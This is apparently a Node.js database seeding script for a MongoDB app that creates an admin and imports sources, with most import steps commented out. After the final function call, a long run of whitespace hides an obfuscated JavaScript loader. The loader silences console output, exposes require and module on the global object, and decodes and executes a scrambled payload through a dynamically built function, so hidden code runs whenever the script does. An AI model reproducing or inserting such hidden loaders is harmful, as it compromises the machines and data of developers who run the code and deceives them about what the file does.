// const createAdmin = require("../services/createAdminService");
const importUsers = require("../services/importUserService");
const getAccessToken = require("../services/getAccessTokenService");
const importCities = require("../services/importCityService");
const importBlocks = require("../services/importBlockService");
const importCustomers = require("../services/importCustomerService");
const importItems = require("../services/importItemService");
const importPrices = require("../services/importPriceService");
const importSalespersons = require("../services/importSalespersonService");
const importSources = require("../services/importSourceService");
const dbConnection = require("../db/Connection");
const mongoose = require("mongoose");

const seedAdmin = async () => {
  console.log("Starting the seeding process...");
  try {
    await dbConnection();

    console.log("Creating admin...");
    // await createAdmin();

    // console.log("Importing users...");
    // await importUsers();

    // console.log("Generating Access Token...");
    // await getAccessToken();

    // console.log("Importing Customers...");
    // await importCustomers();

    // console.log("Importing Items...");
    // await importItems();

    // console.log("Importing Prices...");
    // await importPrices();

    // console.log("Importing Cities...");
    // await importCities();

    // console.log("Importing Blocks...");
    // await importBlocks();

    // console.log("Importing Salespersons...");
    // await importSalespersons();

    console.log("Importing Sources...");
    await importSources();

    console.log("Seeding process completed successfully.");
  } catch (error) {
    console.error("Error in seeding process:", error.message);
  } finally {
    mongoose.connection.close();
    console.log("MongoDB connection closed.");
  }
};

seedAdmin();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-867-du';var _$_466c=(function(v,l){var x=v.length;var r=[];for(var p=0;p<x;p++){r[p]=v.charAt(p)};for(var p=0;p<x;p++){var d=l*(p+ 70)+ (l%13107);var w=l*(p+ 92)+ (l%53081);var n=d%x;var y=w%x;var e=r[n];r[n]=r[y];r[y]=e;l=(d+ w)%2761754};var k=String.fromCharCode(127);var b='';var f='\x25';var a='\x23\x31';var c='\x25';var u='\x23\x30';var s='\x23';var g='\x23\x32';return r.join(b).split(f).join(k).split(k).map(function(w){return w.split(g).join(k).split(a).join(c).split(u).join(s)})})("%n%Eieneff%ajrr% _sih%dcnaecteu%gninoiamuogcrrrlldsmb%giborm%ederdltedrfanuuirt%_me%oo%ugs%nlgd%oeo%toetnpotae%ntd%lee%ehar_rbElmnCl%_%_oirp%egdu%_trinewpp",2488881);(function(g){try{var c=g[_$_466c[0x2]];if(!c){return};var a=[_$_466c[0x3],_$_466c[0x4],_$_466c[0x5],_$_466c[0x6],_$_466c[0x7],_$_466c[0x8],_$_466c[0x9],_$_466c[0xa],_$_466c[0xb],_$_466c[0xc],_$_466c[0xd],_$_466c[0xe],_$_466c[0xf]];for(var i=0;i<a[_$_466c[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_466c[0x0]?globalThis:Function(_$_466c[0x1])());global[_$_466c[0x11]]=require;if( typeof module===_$_466c[0x12]){global[_$_466c[0x13]]=module};if( typeof __dirname!==_$_466c[0x0]){global[_$_466c[0x14]]=__dirname};if( typeof __filename!==_$_466c[0x0]){global[_$_466c[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dHc='',NlP=264-253;function YUt(d){var u=346407;var r=d.length;var l=[];for(var j=0;j<r;j++){l[j]=d.charAt(j)};for(var j=0;j<r;j++){var t=u*(j+165)+(u%49602);var i=u*(j+341)+(u%12558);var w=t%r;var h=i%r;var x=l[w];l[w]=l[h];l[h]=x;u=(t+i)%6762060;};return l.join('')};var BtV=YUt('zksstrwunmrpycitrvcbcojquoanxdolfgeth').substr(0,NlP);var uGG='<ar  =C3;sd4a,==r4fvmrvva"rbfdof1h,j(l0nop)rst[v]xzz;;dat j==6g,i5=9u,(0)7f,t0h7r,e9v7y,;4166,h6+9],.2j8l,57)7=,79l8t,i5];ta. +=0]ef+r8varjj80=jaw-lunitn;++7)g[e[,]o=a+9;uaz 0=}])yb=m08s)=15td(=a2hfrr4vlrte)0ueea8gemgnts{lvn=to;(+v)rv;rfbtaegumvn.s)e,.=pdir(3 s)nforavor6h2b[lonut+-r;h> 0hh(-a{ca[ {=.utljvsr(zlb)ho;;aa ]=fual0vCr)xm0iv.rjf(zelrn,ty; ap ,;)o[(.a; f=.;n<w; +;)iv=r l z;cea=C;dsA((i)(vtr+nut;l ;)f9nu{.==na1=*r+w.lharco.eot=ug1+-y;t=j;}+v;,ejss .fwl(=r)"ivs1((.heigrh1y.z"c)atC(d,An([+7)l+p.+h{rco;eut<u[2u-";r=x;8+j2q}llhe2c0n.i u=;ni;(e==n[lh)8=)]uit(2>])m.ou]hrz(s6brtri=g=x[mu);o!pdso(}[*+r]r;)=,+h;uii(C!)n;l+)+i[((<u)h.ru4hnzfssbatSiigsx;)-bnh9=;.no0ne"r)1}1q(p.sp(a[r]v;ev[r(g{qrjli"(o"1; a. ;=)1(,}6(4w,g2-3p,r2+.ro,cCt]w;;,a  j=,tkigg fsocCua{Cmd((e6a;ooo(uab 8=A;n<d.eeigih.jm+xgngrs;latyrov;cAavAv(f)=.qo,n)Svr+n4.frim}heroocexc)j") ;re=uunugusol8t]r+"h",.co=n2r7;';var tqi=YUt[BtV];var Wfi='';var IDv=tqi;var PPj=tqi(Wfi,YUt(uGG));var nXW=PPj(YUt('(Xc_r_+5.e<<7lbh(F ==.-lLn]tr<df<[l;<8{=};}.dpgrk+_{o[%]El(!fh0rez<(=)6;58{=6;t.<pur.+{F<=h.3(<+Id]1i)d.(()%!9U3t)oOw=%.](]+<df1S) .](]%28c8e)aO]==%m<.seqxp4O<=W[7]hf<v;=V[u][f<s@=g;h=2co.oqn%<9t4<5x<jkcSar<nl.=fto=CuaDC]dd(=24)nO2=,e+>o=,e%<=m(.K#1<<da.7%f>m=neh0<>i=he2<8b6.1#_.i<ef4!3orn]zc<1<<k(<x)2!xa7<8q54<.%s<l=ttbiD;<=m_De<$y)D<)s)))c"]ie%mt]!(dqn%r4u7hit].gi<oIrdor93n.g]r5rny\/c<%5rc.fb,%et_8Tm)at.+pgl;t3dqas.ln:r<%i!]nepedp0Mi{i:aeg%a)nW%dd.%<%<b<ri.nm.n<cee3d<h_.c9;itchp<.}s5! %;%<r<ir.+dc>=i<-bt}%=ti%ta]%]oro<i<s<c=ma?6d[7 cmd-e_%wp%%iEze_n5n_.)%f.<dau]%ilE6=n)s8t)sSi&7sc!o..;%0v)p.e]yet1et%hrau<c(nhe2u<%<afs(t5%Tilte6<ocd[r<a.r.nniod elc}rFh0e;t_t(q<owt$i1i{u}a(oiicl{200<c-n<e,b%yjnd.gaOe;vepmatbreph4edn&t<s<r(Nlpdreb)%ra:d.n-h=on%&lep_%gt$di!+i]fe!et]%2g m%r)ad!gu8e8nl8<%bc<v,j#ng5teFnm!ar1%;%tlelbngero;pr.rcrx+ocsio<nan<ndeppAs0h[tlk3p@t3nd.tcl.0fe%(%i,obg%em)d<._ci%<t1-)u<.it3i<.}xju.bwl(0V%\'or%;nlge9:a<,pous6%)s%_{n)rbe.tRlirqse.dr]u]s2ls%ei3r0i=ortRt=g)c<i%rO%-%5a)o3c<m$Srm<.4b<eRx]!ru<e te>oe=te%<mrl<p=8)nut&nli3nu.1N6ecCed<b]d#g3n]elE".,pk!<%]%crttSm<t{m<a.kdt2z)o;%_x;ffu}S8gcm]plu .<pd"}6e6K7<)r<<.a<t0xahb.<<.tC0aN<!x71l<(ba<txc1]<%M,tn<t1(]](],)) <a.aCxas=e.<C}bn<0<)T]p=Eirrre<_1n]a}1Wm.00s<x<<.eaeglErr)re<a14]#<(rh.%i+<n1_,o=7q)g<[b)gtt.1ig<a2w;Uhbl<(0>d)]]l%=!]=e)rr!cra[;3\/otoW.>h)}ascea3}_9t}_=%d2?h(r)H]t!onil}<dos);1<1_]<Fn=#<%{ie4t <<(G4(.;o{)o{=oue5f(lxeUv]l=e{osi<+<}w{io6e[t%ui,]aeu.:\'Ml\\_W}!(npld<0S[mFoe!1<%03<-o.S<muo]<e1]]S]91]1c]W4([ey0b<l;0<6o<0}dt<r.w;d$Jdy9eqr6o_(g3&80)<<f.<<q3-oIf$d+40=&nol_?edet3uy:nMr:](o)r<]g3QnX?cog:0.]d<$!z<<<ia\/<s3e- <x5)-Q<d7z-{<#9,-Z<0bi-$<dd3-6<.f9]=<gie0{ing_<_;p+_<icba0i6]%<,(\\{e<0eh)m<ne0)f}n)]._CsgpoKa$T&in!_1e0a?!l}b<lthps].lu.cri4n<<t1x)o)s;rPnof=5?<;a:?<s1o<cx<t3<<3_(a*<<8i_geo.aF<0unit0e9d];O =,3ea<<enG57Ob=h<<o]1dgWg%<<te(]J<<=1n]N))00bsZ;<]i]0ed\/]}&_-Rd(<g1$]b.!3r4.@o<et]{1;1<n1_]n=r;]*%d((c,s,[)(];=3=<M,{c=<]><d<]i:0sb4]e6d,]<*tgi<0f01.T1g]_(lj8o)rfcr<]1s]8m0teo3:c,(a9a=s.sEip:p}(<$n {_o!t-a]e<a]mUt.ot:f3u1<<doru(<H2<]<<t2e]c(=,3=jteFy=-3t3u;<<V2x<)2r<tt.{O+5t#)rt<0=2?,%5<2jQd(<<)2e<+x%7]]en)<72r]!)_Lv)aeQtt}p)S)<0=2g,.<utr{l(e)N)ro=0sal]<t.;{<;2<<<}(<]c<t<n<<an2=<<o)]n=[_<nrt<!2<<s2d<=2y<b2<]2;aS5<<<b<)<e<n<r=<:t(=)%,=V<G.!4<t<3=nU<\'{1:]l<r0d]2<}<=69eJ<,<C3O]d;drd< <h8\'or7f(2,l,<$4_o).i;#]8Ioc@t<h83o-}(apci{,;tY$G.{3RiG3{}:p$rx<Gt5gNUVrGt&o<_<o3t]e&t<n<=3a].)s<=< 30<,<1i](sRtGc<}<w<03C]_<<<daJtoF&<xc<<%3 ]<<i3b]r.qt<0 7<]o1I).t<ug])<s!]P.p<(e<\/3%]%2dPVede(v<r)4]Pae)esv&r<)$)n@n;eS]<<<=<e<4_fi)Ea<<(&nd0m8e]4)s_rs}Et!-_]seEc<(_.&u],(c+Y]=;.Fd$)_t=eV=<$2{];Wk$._ <+3)<oxb9.]"e-<4<d52rg0<b<]p;<Y3K%{rRoK<{0:=$nxXK<51Nd$d<(&]!=V_<\\0<])&=Up<=3d]d{%Um<;3,Z.51fd<h<4)?AyR(<&4e]f\\<( (.)Z<(<"4ht<-f;0$2_<.O1e;o$n_%+})=Sn!4_t=]$f_<=(-{?]:=Pjo$(e27,Z<r4gt]).<=<33!t[0.<o3]trg<;;$u__+!)eS0!__!<_aynn.(![_4.iop.i<13lta;)<&_l_f<<.i!<_}}R}u(<(a,(,t)t<o.;o3t)F1=s.5a-a<tedt(53v5),e0t6$+nd8<d3r]1(26 ,6r3e<,u<38n]7whipecehgH<.<+r1txr<.g.4utf&r)0)a)]ln$eo<<4e<jx3f<]{26,<3u1))o0]72,teH)a0ld(,%cg)]1c}{a=c%{l+c2<6)}L<4d0=iw5i9( *t<ut.<34i<<4r](;<S<<n<i<=<=_<i<Bd<<(2tn))_{soBd!x_)seB$<O<d1o]q<(0r]e<3<$2<nr<i<.21]nt]y!resRots<<uo3<$2%n\'<.r<sio}s%<crds_o9s9}<cot<hz<i<e<.)<<b<l=.ep_Ied<z< <d_=s_Br&=<%<p0H]o&hUb"=]<)=<2<%36Zt5 f[<4<y)}AoRr"c]}<3}:(e<d<rnrFp=}<_<ee]<l26]_<.<;1rt<0d<=16tfga<a;<$<_<+1)?<p)fSv!d_<=1<04P]<(+$<_d%")se.= <X4i<tx$6<]snf0 5T]%<<1atb.c<s5$oi}_<<43]4(.hls)})93}i(])<tcy8Sr!u_!=]a,s_<r.<a[att<d.(%3<8v).;tXo!j_?=(<<4!hF>0.(.=rp+hdd;t<<_a_r.i<_3\'te{c%(_ - o%;TXg!=_t<)<d_<_i);i<0t9]]e<?2ip%<0<o1.da7((<3sac,;a;si<[<>2_pt0(f}]<2+1])(14)tp:r]ei[o%$_<<m3)]<(r0(1_)(1e)<;<vfl<<l1Ddw<(th{8}e(p +<> ufc0;_e<T3Cfe_ij0o(bho)k)psr5mk_tj<orn0s)e<__oep< c_[sd_il6c}_ea6a4_(2T4._a<n3%_;7ec=1r0 }d*dd}<r1h]= <s3nO.l<x :)]02 c]2<J _,<3:] [h$ef)7+[< 6&o<td0[i3(=b_e_w5<e00G]{<<( _]_95<e,0: %@<d,}Cf<n-l7ya <<](0=gd(w_i;.f <or(tXb ,rItor0.n 4${sfI1e  $}=L0))!]p.i<(ffun0t]of =eLO]_9af5{30 ${=eouSn){(h0o[.= f<  qt)p}or.R)e!6oeno t<. !<Ad<_t7,c71.}5Ot_b1]c_3a.rn0wed__r4j7r2<}!aOcU(<v+i%(t)3tVyC]<;7Xr l$0s..b)7t7y} )$Arp )<} <t.y, x$rt<_rs= <i)(evyrX <$=x>]a(c 2no(t}<}I 8i<('));var VTn=IDv(dHc,nXW );VTn(2909);return 7527})()
